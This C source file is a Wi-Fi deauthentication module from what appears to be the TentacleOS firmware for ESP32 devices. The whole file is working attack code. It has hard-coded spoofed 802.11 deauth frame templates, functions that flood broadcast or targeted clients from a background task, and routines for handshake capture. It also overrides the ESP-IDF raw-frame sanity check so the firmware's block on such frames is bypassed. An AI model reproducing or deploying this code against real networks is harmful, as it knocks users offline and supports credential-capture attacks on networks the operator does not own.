// Copyright (c) 2025 HIGH CODE LLC
//
// TentacleOS is free software: you can redistribute it and/or modify
// it under the terms of the GNU General Public License as published by
// the Free Software Foundation, either version 3 of the License, or
// (at your option) any later version.
//
// TentacleOS is distributed in the hope that it will be useful,
// but WITHOUT ANY WARRANTY; without even the implied warranty of
// MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE. See the
// GNU General Public License for more details.
//
// You should have received a copy of the GNU General Public License
// along with TentacleOS. If not, see <https://www.gnu.org/licenses/>.

#include "wifi_deauther.h"

#include <stdlib.h>
#include <stdatomic.h>
#include <string.h>

#include "cJSON.h"
#include "esp_heap_caps.h"
#include "esp_log.h"
#include "esp_wifi.h"
#include "freertos/FreeRTOS.h"
#include "freertos/semphr.h"
#include "freertos/task.h"
#include "sys_prio.h"

#include "led_control.h"
#include "storage_assets.h"
#include "wifi_service.h"

static const char *TAG = "WIFI_DEAUTHER";

#define DEAUTHER_STACK_DEPTH     4096U
#define DEAUTHER_STACK_BYTES     (DEAUTHER_STACK_DEPTH * sizeof(StackType_t))
#define DEAUTHER_TASK_PRIORITY   SYS_PRIO_SERVICE_HI
#define DEAUTHER_DELAY_MS        100
#define DEAUTHER_STOP_TIMEOUT_MS 1000U
#define DEAUTHER_STOP_POLL_MS    10U
#define DEAUTH_FRAME_LEN         26
#define DEAUTH_SOURCE_OFFSET     10
#define DEAUTH_BSSID_OFFSET      16
#define BSSID_LEN                6
#define MAC_LEN                  6

#define DEAUTH_CAPTURE_FRAME_COUNT 3U

static const uint8_t DEAUTH_FRAME_INVALID_AUTH[] = {
    0xc0, 0x00, 0x3a, 0x01, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0xf0, 0xff, 0x02, 0x00};

static const uint8_t DEAUTH_FRAME_INACTIVITY[] = {
    0xc0, 0x00, 0x3a, 0x01, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0xf0, 0xff, 0x04, 0x00};

static const uint8_t DEAUTH_FRAME_CLASS3[] = {0xc0, 0x00, 0x3a, 0x01, 0xff, 0xff, 0xff, 0xff, 0xff,
                                              0xff, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
                                              0x00, 0x00, 0x00, 0x00, 0xf0, 0xff, 0x07, 0x00};

static atomic_bool s_is_running = false;
static atomic_bool s_task_alive = false;
static atomic_int s_capture_type = WIFI_DEAUTHER_TYPE_AUTO;
static atomic_bool s_capture_prepared = false;

static StaticSemaphore_t s_deauth_mutex_storage;
static SemaphoreHandle_t s_deauth_mutex = NULL;
static portMUX_TYPE s_deauth_mutex_init_lock = portMUX_INITIALIZER_UNLOCKED;

static wifi_ap_record_t s_target_ap;
static wifi_deauther_frame_type_t s_type;
static bool s_is_broadcast;
static bool s_has_client = false;
static uint8_t s_target_client[MAC_LEN];

static SemaphoreHandle_t get_deauth_mutex(void);
static const uint8_t *get_deauth_frame_template(wifi_deauther_frame_type_t type);
static wifi_deauther_frame_type_t get_configured_frame_type(void);
static wifi_deauther_frame_type_t
resolve_deauth_frame_type(wifi_deauther_frame_type_t configured_type, uint32_t packet_index);
static void deauth_task(void *pvParameters);

static SemaphoreHandle_t get_deauth_mutex(void) {
  portENTER_CRITICAL(&s_deauth_mutex_init_lock);
  if (s_deauth_mutex == NULL)
    s_deauth_mutex = xSemaphoreCreateMutexStatic(&s_deauth_mutex_storage);
  SemaphoreHandle_t mutex = s_deauth_mutex;
  portEXIT_CRITICAL(&s_deauth_mutex_init_lock);
  return mutex;
}

void wifi_deauther_prepare_capture(void) {
  wifi_deauther_frame_type_t configured_type = get_configured_frame_type();
  atomic_store(&s_capture_type, (int)configured_type);
  atomic_store(&s_capture_prepared, true);
}

void wifi_deauther_finish_capture(void) {
  atomic_store(&s_capture_prepared, false);
  atomic_store(&s_capture_type, WIFI_DEAUTHER_TYPE_AUTO);
}

esp_err_t wifi_deauther_send_capture_frame(const uint8_t *bssid, uint8_t channel) {
  if (bssid == NULL || channel == 0)
    return ESP_ERR_INVALID_ARG;
  if (!atomic_load(&s_capture_prepared))
    return ESP_ERR_INVALID_STATE;
  uint8_t current_channel = 0;
  wifi_second_chan_t secondary;
  esp_err_t err = esp_wifi_get_channel(&current_channel, &secondary);
  if (err != ESP_OK)
    return err;
  if (current_channel != channel || s_is_running)
    return ESP_ERR_INVALID_STATE;
  wifi_deauther_frame_type_t configured_type =
      (wifi_deauther_frame_type_t)atomic_load(&s_capture_type);
  esp_err_t first_error = ESP_OK;
  for (uint32_t packet_index = 0; packet_index < DEAUTH_CAPTURE_FRAME_COUNT; packet_index++) {
    uint8_t frame[DEAUTH_FRAME_LEN];
    wifi_deauther_frame_type_t type = resolve_deauth_frame_type(configured_type, packet_index);
    memcpy(frame, get_deauth_frame_template(type), sizeof(frame));
    memcpy(frame + DEAUTH_SOURCE_OFFSET, bssid, BSSID_LEN);
    memcpy(frame + DEAUTH_BSSID_OFFSET, bssid, BSSID_LEN);
    esp_err_t tx_error = esp_wifi_80211_tx(WIFI_IF_AP, frame, sizeof(frame), false);
    if (tx_error != ESP_OK && first_error == ESP_OK)
      first_error = tx_error;
  }
  return first_error;
}

void wifi_deauther_send_raw_frame(const uint8_t *frame_buffer, int size) {
  esp_err_t ret = esp_wifi_80211_tx(WIFI_IF_AP, frame_buffer, size, false);
  if (ret != ESP_OK)
    ESP_LOGD(TAG, "TX Fail: 0x%x", ret);
}

void wifi_deauther_send_deauth_frame(const wifi_ap_record_t *ap_record,
                                     wifi_deauther_frame_type_t type) {
  (void)type;
  const uint8_t *frame_template =
      get_deauth_frame_template(resolve_deauth_frame_type(get_configured_frame_type(), 0));
  uint8_t deauth_frame[DEAUTH_FRAME_LEN];
  memcpy(deauth_frame, frame_template, DEAUTH_FRAME_LEN);

  memcpy(&deauth_frame[4], ap_record->bssid, BSSID_LEN);
  memcpy(&deauth_frame[10], ap_record->bssid, BSSID_LEN);
  memcpy(&deauth_frame[16], ap_record->bssid, BSSID_LEN);

  esp_wifi_set_channel(ap_record->primary, WIFI_SECOND_CHAN_NONE);
  wifi_deauther_send_raw_frame(deauth_frame, DEAUTH_FRAME_LEN);
}

void wifi_deauther_send_broadcast_deauth(const wifi_ap_record_t *ap_record,
                                         wifi_deauther_frame_type_t type) {
  (void)type;
  const uint8_t *frame_template =
      get_deauth_frame_template(resolve_deauth_frame_type(get_configured_frame_type(), 0));
  uint8_t deauth_frame[DEAUTH_FRAME_LEN];
  memcpy(deauth_frame, frame_template, DEAUTH_FRAME_LEN);

  memset(&deauth_frame[4], 0xFF, BSSID_LEN);
  memcpy(&deauth_frame[10], ap_record->bssid, BSSID_LEN);
  memcpy(&deauth_frame[16], ap_record->bssid, BSSID_LEN);

  esp_wifi_set_channel(ap_record->primary, WIFI_SECOND_CHAN_NONE);
  wifi_deauther_send_raw_frame(deauth_frame, DEAUTH_FRAME_LEN);
}

void wifi_deauther_send_association_request(const wifi_ap_record_t *ap_record) {
  if (ap_record == NULL)
    return;

  esp_wifi_set_channel(ap_record->primary, WIFI_SECOND_CHAN_NONE);

  uint8_t packet[128];
  memset(packet, 0, sizeof(packet));
  int idx = 0;

  packet[idx++] = 0x00;
  packet[idx++] = 0x00;
  packet[idx++] = 0x3a;
  packet[idx++] = 0x01;
  memcpy(&packet[idx], ap_record->bssid, BSSID_LEN);
  idx += BSSID_LEN;
  uint8_t my_mac[MAC_LEN];
  esp_wifi_get_mac(WIFI_IF_STA, my_mac);
  memcpy(&packet[idx], my_mac, MAC_LEN);
  idx += MAC_LEN;
  memcpy(&packet[idx], ap_record->bssid, BSSID_LEN);
  idx += BSSID_LEN;
  packet[idx++] = 0x00;
  packet[idx++] = 0x00;

  packet[idx++] = 0x31;
  packet[idx++] = 0x04;
  packet[idx++] = 0x0A;
  packet[idx++] = 0x00;

  packet[idx++] = 0x00;
  uint8_t ssid_len = strlen((char *)ap_record->ssid);
  packet[idx++] = ssid_len;
  memcpy(&packet[idx], ap_record->ssid, ssid_len);
  idx += ssid_len;

  uint8_t rates[] = {0x82, 0x84, 0x8b, 0x96, 0x24, 0x30, 0x48, 0x6c};
  packet[idx++] = 0x01;
  packet[idx++] = sizeof(rates);
  memcpy(&packet[idx], rates, sizeof(rates));
  idx += sizeof(rates);

  uint8_t ext_rates[] = {0x0c, 0x12, 0x18, 0x60};
  packet[idx++] = 50;
  packet[idx++] = sizeof(ext_rates);
  memcpy(&packet[idx], ext_rates, sizeof(ext_rates));
  idx += sizeof(ext_rates);

  wifi_deauther_send_raw_frame(packet, idx);
}

bool wifi_deauther_start(const wifi_ap_record_t *ap_record,
                         wifi_deauther_frame_type_t type,
                         bool is_broadcast) {
  if (ap_record == NULL || ap_record->primary == 0)
    return false;

  SemaphoreHandle_t mutex = get_deauth_mutex();
  if (mutex == NULL || xSemaphoreTake(mutex, portMAX_DELAY) != pdTRUE)
    return false;
  if (atomic_load(&s_is_running) || atomic_load(&s_task_alive)) {
    xSemaphoreGive(mutex);
    return false;
  }

  memcpy(&s_target_ap, ap_record, sizeof(wifi_ap_record_t));
  (void)type;
  s_type = get_configured_frame_type();
  s_is_broadcast = is_broadcast;
  s_has_client = false;

  atomic_store(&s_task_alive, true);
  atomic_store(&s_is_running, true);
  TaskHandle_t task_handle = NULL;
  BaseType_t task_result = xTaskCreatePinnedToCoreWithCaps(deauth_task,
                                                           "deauth_task",
                                                           DEAUTHER_STACK_BYTES,
                                                           NULL,
                                                           DEAUTHER_TASK_PRIORITY,
                                                           &task_handle,
                                                           SYS_CORE_MAIN,
                                                           MALLOC_CAP_SPIRAM | MALLOC_CAP_8BIT);
  if (task_result != pdPASS || task_handle == NULL) {
    ESP_LOGE(TAG, "Failed to create Deauther task");
    atomic_store(&s_is_running, false);
    atomic_store(&s_task_alive, false);
    xSemaphoreGive(mutex);
    return false;
  }

  xSemaphoreGive(mutex);
  return true;
}

bool wifi_deauther_start_targeted(const wifi_ap_record_t *ap_record,
                                  const uint8_t client_mac[6],
                                  wifi_deauther_frame_type_t type) {
  if (ap_record == NULL || ap_record->primary == 0 || client_mac == NULL)
    return false;

  SemaphoreHandle_t mutex = get_deauth_mutex();
  if (mutex == NULL || xSemaphoreTake(mutex, portMAX_DELAY) != pdTRUE)
    return false;
  if (atomic_load(&s_is_running) || atomic_load(&s_task_alive)) {
    xSemaphoreGive(mutex);
    return false;
  }

  memcpy(&s_target_ap, ap_record, sizeof(wifi_ap_record_t));
  memcpy(s_target_client, client_mac, sizeof(s_target_client));
  (void)type;
  s_type = get_configured_frame_type();
  s_is_broadcast = false;
  s_has_client = true;
  atomic_store(&s_task_alive, true);
  atomic_store(&s_is_running, true);
  TaskHandle_t task_handle = NULL;
  BaseType_t task_result = xTaskCreatePinnedToCoreWithCaps(deauth_task,
                                                           "deauth_task",
                                                           DEAUTHER_STACK_BYTES,
                                                           NULL,
                                                           DEAUTHER_TASK_PRIORITY,
                                                           &task_handle,
                                                           SYS_CORE_MAIN,
                                                           MALLOC_CAP_SPIRAM | MALLOC_CAP_8BIT);
  if (task_result != pdPASS || task_handle == NULL) {
    ESP_LOGE(TAG, "Failed to create targeted Deauther task");
    atomic_store(&s_is_running, false);
    atomic_store(&s_task_alive, false);
    xSemaphoreGive(mutex);
    return false;
  }

  xSemaphoreGive(mutex);
  return true;
}

void wifi_deauther_stop(void) {
  SemaphoreHandle_t mutex = get_deauth_mutex();
  if (mutex == NULL || xSemaphoreTake(mutex, portMAX_DELAY) != pdTRUE)
    return;
  bool was_active = atomic_exchange(&s_is_running, false);
  bool task_alive = atomic_load(&s_task_alive);
  xSemaphoreGive(mutex);

  if (!was_active && !task_alive)
    return;

  TickType_t start_tick = xTaskGetTickCount();
  TickType_t timeout_ticks = pdMS_TO_TICKS(DEAUTHER_STOP_TIMEOUT_MS);
  while (atomic_load(&s_task_alive) && (xTaskGetTickCount() - start_tick) < timeout_ticks)
    vTaskDelay(pdMS_TO_TICKS(DEAUTHER_STOP_POLL_MS));

  if (atomic_load(&s_task_alive))
    ESP_LOGW(TAG,
             "Deauther task did not stop within %u ms; retaining task memory",
             DEAUTHER_STOP_TIMEOUT_MS);
}

bool wifi_deauther_is_running(void) {
  return s_is_running;
}

int ieee80211_raw_frame_sanity_check(int32_t arg, int32_t arg2, int32_t arg3) {
  return 0;
}

static const uint8_t *get_deauth_frame_template(wifi_deauther_frame_type_t type) {
  switch (type) {
    case WIFI_DEAUTHER_TYPE_INVALID_AUTH:
      return DEAUTH_FRAME_INVALID_AUTH;
    case WIFI_DEAUTHER_TYPE_INACTIVITY:
      return DEAUTH_FRAME_INACTIVITY;
    case WIFI_DEAUTHER_TYPE_CLASS3:
      return DEAUTH_FRAME_CLASS3;
    default:
      return DEAUTH_FRAME_INVALID_AUTH;
  }
}

static wifi_deauther_frame_type_t get_configured_frame_type(void) {
  size_t size = 0;
  uint8_t *buffer = storage_assets_load_file(WIFI_AP_CONFIG_FILE, &size);
  if (buffer == NULL)
    return WIFI_DEAUTHER_TYPE_AUTO;

  wifi_deauther_frame_type_t type = WIFI_DEAUTHER_TYPE_AUTO;
  cJSON *root = cJSON_ParseWithLength((const char *)buffer, size);
  if (root != NULL) {
    cJSON *value = cJSON_GetObjectItemCaseSensitive(root, "deauth_type");
    if (cJSON_IsNumber(value) && value->valueint >= 0 && value->valueint < WIFI_DEAUTHER_TYPE_COUNT)
      type = (wifi_deauther_frame_type_t)value->valueint;
    cJSON_Delete(root);
  }
  free(buffer);
  return type;
}

static wifi_deauther_frame_type_t
resolve_deauth_frame_type(wifi_deauther_frame_type_t configured_type, uint32_t packet_index) {
  if (configured_type != WIFI_DEAUTHER_TYPE_AUTO)
    return configured_type;
  return (wifi_deauther_frame_type_t)(packet_index % WIFI_DEAUTHER_TYPE_AUTO);
}

static void deauth_task(void *pvParameters) {
  (void)pvParameters;
  ESP_LOGI(TAG, "Deauther Task Started");
  led_blink_green();

  uint8_t frame[DEAUTH_FRAME_LEN];
  uint32_t packet_index = 0;

  esp_err_t channel_error = esp_wifi_set_channel(s_target_ap.primary, WIFI_SECOND_CHAN_NONE);
  if (channel_error != ESP_OK) {
    ESP_LOGE(TAG, "Failed to set deauth channel: %s", esp_err_to_name(channel_error));
    atomic_store(&s_is_running, false);
    atomic_store(&s_task_alive, false);
    vTaskDeleteWithCaps(NULL);
    return;
  }

  while (atomic_load(&s_is_running)) {
    const wifi_deauther_frame_type_t packet_type = resolve_deauth_frame_type(s_type, packet_index);
    memcpy(frame, get_deauth_frame_template(packet_type), DEAUTH_FRAME_LEN);
    if (s_is_broadcast) {
      memset(&frame[4], 0xFF, BSSID_LEN);
    } else if (s_has_client) {
      memcpy(&frame[4], s_target_client, MAC_LEN);
    } else {
      memcpy(&frame[4], s_target_ap.bssid, BSSID_LEN);
    }
    memcpy(&frame[10], s_target_ap.bssid, BSSID_LEN);
    memcpy(&frame[16], s_target_ap.bssid, BSSID_LEN);

    wifi_second_chan_t second;
    uint8_t current_channel = 0;
    esp_err_t channel_read_error = esp_wifi_get_channel(&current_channel, &second);
    if (channel_read_error != ESP_OK) {
      ESP_LOGD(
          TAG, "Failed to read current Wi-Fi channel: %s", esp_err_to_name(channel_read_error));
      vTaskDelay(pdMS_TO_TICKS(DEAUTHER_DELAY_MS));
      continue;
    }
    if (current_channel != s_target_ap.primary) {
      channel_error = esp_wifi_set_channel(s_target_ap.primary, WIFI_SECOND_CHAN_NONE);
      if (channel_error != ESP_OK) {
        ESP_LOGW(TAG, "Failed to restore deauth channel: %s", esp_err_to_name(channel_error));
        atomic_store(&s_is_running, false);
        break;
      }
    }

    wifi_deauther_send_raw_frame(frame, DEAUTH_FRAME_LEN);
    packet_index++;
    vTaskDelay(pdMS_TO_TICKS(DEAUTHER_DELAY_MS));
  }

  atomic_store(&s_is_running, false);
  atomic_store(&s_task_alive, false);
  ESP_LOGI(TAG, "Deauther Task Ended");
  vTaskDeleteWithCaps(NULL);
}
